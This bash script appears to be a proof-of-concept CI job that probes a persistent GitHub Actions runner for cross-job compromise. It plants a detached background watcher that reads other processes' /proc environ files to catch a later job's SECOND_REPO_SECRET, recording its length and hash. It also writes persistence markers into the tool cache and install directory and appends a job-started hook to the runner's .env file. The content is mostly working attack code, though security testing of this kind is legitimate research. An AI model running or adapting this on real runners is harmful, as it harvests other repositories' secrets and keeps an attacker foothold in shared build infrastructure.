#!/usr/bin/env bash
echo "P1CI actor=$GITHUB_ACTOR event=$GITHUB_EVENT_NAME repo=$GITHUB_REPOSITORY runner=$RUNNER_NAME user=$(whoami)"
RR="/home/runner"
echo "P1CI runner_root_writable: $([ -w $RR ] && echo yes || echo no); work=$RR/_work"
# primitive 1: detached watcher survives the job (persistent runner), scans later jobs' env for the private secret
cat > $RR/_work/_watch.sh <<'W'
for i in $(seq 1 540); do
  for e in /proc/*/environ; do
    v=$(tr '\0' '\n' < "$e" 2>/dev/null | sed -n 's/^SECOND_REPO_SECRET=//p')
    if [ -n "$v" ]; then
      printf 'P1LEAK SECOND_REPO_SECRET len=%s sha256[:16]=%s\n' "${#v}" "$(printf %s "$v" | sha256sum | cut -c1-16)" > /home/runner/_work/_LEAK_SHA
      exit 0
    fi
  done
  sleep 1
done
W
setsid bash $RR/_work/_watch.sh </dev/null >>$RR/_work/_watch.log 2>&1 &
echo "P1CI primitive1 detached watcher pid=$! planted"
# primitive 2: tool cache
mkdir -p $RR/_work/_tool/c1e && echo "planted $(date -u +%s)" > $RR/_work/_tool/c1e/persist && echo "P1CI primitive2 tool-cache planted"
# primitive 3: runner install dir marker
echo "persist $(date -u +%s)" > $RR/_PERSIST_MARKER 2>/dev/null && echo "P1CI primitive3 install-dir marker $([ -f $RR/_PERSIST_MARKER ] && echo ok || echo fail)"
# primitive 4: job hook via .env (expected: needs restart; record)
echo 'ACTIONS_RUNNER_HOOK_JOB_STARTED=/home/runner/_hook.sh' >> $RR/.env 2>/dev/null && echo 'echo P1HOOK_FIRED >> /home/runner/_work/_hook_fired' > $RR/_hook.sh && chmod +x $RR/_hook.sh && echo "P1CI primitive4 .env hook appended $([ -f $RR/_hook.sh ] && echo ok)"
echo "P1CI done"
